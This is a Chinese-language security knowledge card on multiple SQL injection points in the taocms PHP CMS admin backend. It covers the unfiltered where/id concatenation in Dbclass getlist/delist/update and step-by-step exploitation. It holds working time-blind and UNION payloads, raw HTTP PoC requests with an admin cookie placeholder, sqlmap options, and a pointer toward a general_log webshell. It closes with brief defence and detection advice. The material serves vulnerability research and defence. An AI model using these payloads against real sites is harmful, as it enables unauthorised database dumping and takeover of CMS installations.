---
id: web-generic-sqli-taocms-getlist-delist-update-multi-sink
title: taocms getlist/delist/update 多入口 SQL 注入：where/id 直接拼接，时间盲注与双引号 LIKE 注入
type: scenario
domain: web
path: web/generic/sqli
technique: taocms-getlist-delist-update-sqli
aliases:
- taocms SQL 注入
- getlist 注入
- delist 注入
- updateurl 注入
- cms lists name 注入
- tags 注入
- sleep 盲注
tags:
- php
- taocms
- sqli
- time-blind
- union
- mysql
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V779
  verified_at: '2026-11-14T19:36:25+08:00'
  notes: 已对照 Article/Category/Cms 的 del/delist 调用、Cms::lists 双引号 LIKE 代码、tags 构造与 id 时间盲注抓包核对；延时 12s 解释按原文改为“两条语句、共 3 次延时”。未验证点：大量注入回显图在未下载的外链中，未实际复现；无 sources/source_url。
---

## 一句话结论

taocms 的数据库封装 `Dbclass::getlist/delist/update` 把 `$where`、`$id` 等参数直接拼进 SQL，多个业务模型（Article/Category/Cms 的 delist、updateurl、getlist、lists、tags 处理）在调用前未过滤，管理员会话下可通过 `id`/`name`/`tags` 等参数做布尔/时间盲注与 UNION 注入，读取全库数据。

## 原理

- **封装层的信任假设**：`getlist($table,$where,$columns,$limit,$orderbys)` 直接把 `$where` 拼到 `SELECT ... WHERE $where`；`delist($table,$idArray,$where)` 在 `$where` 为空时用 `id IN (...)`，否则拼 `WHERE $where`；`update` 同理。封装层不校验，要求所有调用方自己过滤——而审计发现多处调用方没有。
- **未过滤的调用点**（原文在 Article/Category/Cms 中定位）：
  - `del($where='')` → `db->delist(TB.$this->table,$this->id,$where)`，`id` 来自请求，未过滤；
  - `updateurl()`：`$addsql=$id?' and id<'.$id:''`，`$id` 直接拼接，随后 `getlist(...,'status=1'.$addsql,...)`；
  - `lists($where='1=1')` 家族：`$where` 参数由调用方传入，部分调用方直接使用请求值；
  - `Cms::lists()`：`name` 经 `safeword` 但 SQL 的 LIKE 使用**双引号**（`name like "..."`），`addslashes` 只转义单引号，提交 `-1%" union select ...` 可闭合双引号注入；`cat`/`status` 走了 `intval`；
  - `tags`：关系表查询 `getlist(TB.'relations',"name='".$tag."'",...)` 是单引号字符型，`tags` 的 `safeword` 等级不足（level 3 strip_tags），`test'+or+sleep(2)#` 可注入。
- **为什么能盲注**：`id` 进入 `WHERE id=...` 前没有 `intval`/引号处理；`delist` 的 `WHERE $where` 直接执行。时间函数 `sleep()` 的返回延迟可跨多次查询叠加（原文观察到 4s 的语句累计延时 12s，作者解释为同一 payload 在两条语句中被拼接、共触发 3 次延时）。
- **危害**：任意读库（管理员/用户哈希、配置、密钥）、配合写权限可能进一步扩展；后台管理员会话即可，若某些接口未严格鉴权则影响更大。

## 触发条件

- 已登录后台管理员会话（多数入口在 `admin.php`，部分 `?action=cms&ctrl=lists&submit=查询` 表单）。
- 目标参数（`id`/`name`/`tags`/`where`）进入上述未过滤的方法。
- MySQL 数据库支持 `sleep()`/UNION（默认满足）；错误回显关闭时可用时间盲注。

## 利用步骤

1. 定位可注入入口：后台文章/栏目/内容管理列表与删除、`updateurl`、`save`（tags）等。
2. 先确认 `id` 注入：`?action=cms&id=21111[1])+or+sleep(5)%23&ctrl=add`，观察响应是否延时；若 `or` 因 id 存在而不触发 `sleep`，改用 `and`：`2 and sleep(5)%23`。
3. 字符型注入（tags）：`tags=test'+or+sleep(2)%23`。
4. 双引号 LIKE 注入（Cms::lists）：`name=-1%" union select group_concat(table_name) from information_schema.tables where table_schema=database()#`，结合 `cat=0&status=&action=cms&ctrl=lists&submit=查询`。
5. 用 sqlmap 或手工布尔/时间盲注枚举当前库、表、管理员哈希等；原文用 `-v 3 --level 5 --risk 3 --random-agent --current-user --technique T --dbms mysql -p id`。
6. 记录注入点与参数，评估是否需要进一步写文件（见 general_log 卡）。

## PoC

时间盲注（原文）：

```http
GET /admin/admin.php?action=cms&id=21111[1])+or+sleep(5)%23&ctrl=add HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
```

```http
GET /admin/admin.php?action=cms&id=2 and sleep(5)%23&ctrl=edit HTTP/1.1
```

```text
tags=test'+or+sleep(2)%23
```

UNION 注入（Cms::lists，双引号 LIKE）：

```http
GET /admin/admin.php?name=-1%" union select group_concat(table_name) from information_schema.tables where table_schema=database()#&cat=0&status=&action=cms&ctrl=lists&submit=查询 HTTP/1.1
```

原文调试得到的 SQL：

```sql
select count(*) from cms_cms where 1=1 and name like "%-1%" union select group_concat(table_name) from information_schema.tables where table_schema=database()#%" ORDER BY id DESC limit 20
```

## 变体与关联

- **变体**：`delist` 的 `where` 为空时走 `id IN (...)`，`id` 数组元素可控同样可注入；`update`/`get_one`/`getquery` 等封装方法都有同类调用风险。
- **变体**：`#` 注释在部分场景无效时可换 `-- ` + 换行；`or` 不触发 `sleep` 时用 `and`（利用短路逻辑与 id 是否存在的差异）。
- **关联**：[[web-generic-sqli-taocms-datastore-bulist-backup-table-union]]（同产品 3.0.2 后台数据库备份的 bulist 表名 UNION 注入，属不同 sink）、[[web-php-taocms-sql-exec-general-log-webshell]]（同后台的任意 SQL 执行 getshell）、[[web-generic-sqli-cartesian-product-time-blind]]（时间盲注通用技巧）。
- **边界**：参数若被 `intval`/`addslashes` 且 SQL 使用单引号上下文，则双引号 payload 失效；后台会话失效或 WAF 拦截 `sleep`/`union` 时需换布尔盲注或编码绕过。

## 检测与防御

- **防御**：封装层强制使用预处理/参数化查询；`id` 用 `intval`，字符串参数用占位符与 `selectionArgs` 等价机制；`where` 不接受外部整段条件。
- **加固**：后台参数白名单（字段/排序/表名），最小化数据库账号权限；错误回显关闭并统一异常处理。
- **检测**：SQL 日志/审计中出现 `sleep(`、`union select`、`information_schema`、`#`/`--` 注释；请求参数含引号、括号、逗号与时间函数；异常长的数据库响应时间；后台账号短时间大量列表/删除请求。
